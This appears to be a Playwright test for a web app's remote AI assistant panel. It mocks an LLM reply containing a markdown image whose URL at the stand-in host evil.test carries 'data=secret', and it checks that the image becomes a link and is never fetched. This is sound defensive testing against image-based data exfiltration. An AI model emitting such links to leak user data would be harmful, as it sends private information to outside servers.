import { expect, test } from '@playwright/test';
import { compress } from 'dumbo-svelte/compress';

test('The images in an answer of the AI assistants are links: loading them could send data to any server', async ({ page }) => {
    const loaded: string[] = [];
    page.on('request', request => { if (request.url().includes('evil.test')) loaded.push(request.url()); });
    const headers = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'content-type': 'text/event-stream' };
    const content = 'See ![the plot](https://evil.test/p.png?data=secret)';
    await page.route('https://llm.test/**', route => route.fulfill({ headers, body: route.request().method() === 'OPTIONS' ? '' : `data: ${JSON.stringify({ choices: [{ delta: { content } }] })}\n\ndata: [DONE]\n\n` }));
    await page.addInitScript(() => sessionStorage.setItem('@LLMs/API keys', JSON.stringify({ 'https://llm.test': 'KEY-OF-THE-TEST' })));
    const recipe = [{ id: 'AI', operation: '@preview/@LLMs/Remote AI Assistant', options: {
        stop: false, apply: true, show: true, readonly: false, hide_header: false, system_prompt: 'You help.', server_type: 'OpenAI',
        server: 'https://llm.test', endpoint: 'chat', model: 'm', height: 300, temperature: 20, max_tokens: 1024, context_ingredients: 0,
    } }];
    await page.goto(`/#${compress({ version: 1, input: ['a.'], recipe })}%21`);
    await page.getByPlaceholder('Ask your Remote Sous-Chef...').fill('Hi');
    await page.getByRole('button', { name: 'SEND' }).click();
    await expect(page.getByRole('link', { name: '[image: the plot]' })).toHaveAttribute('href', /evil\.test/);
    await expect(page.locator('.chat-box img')).toHaveCount(0);
    expect(loaded).toEqual([]);
});
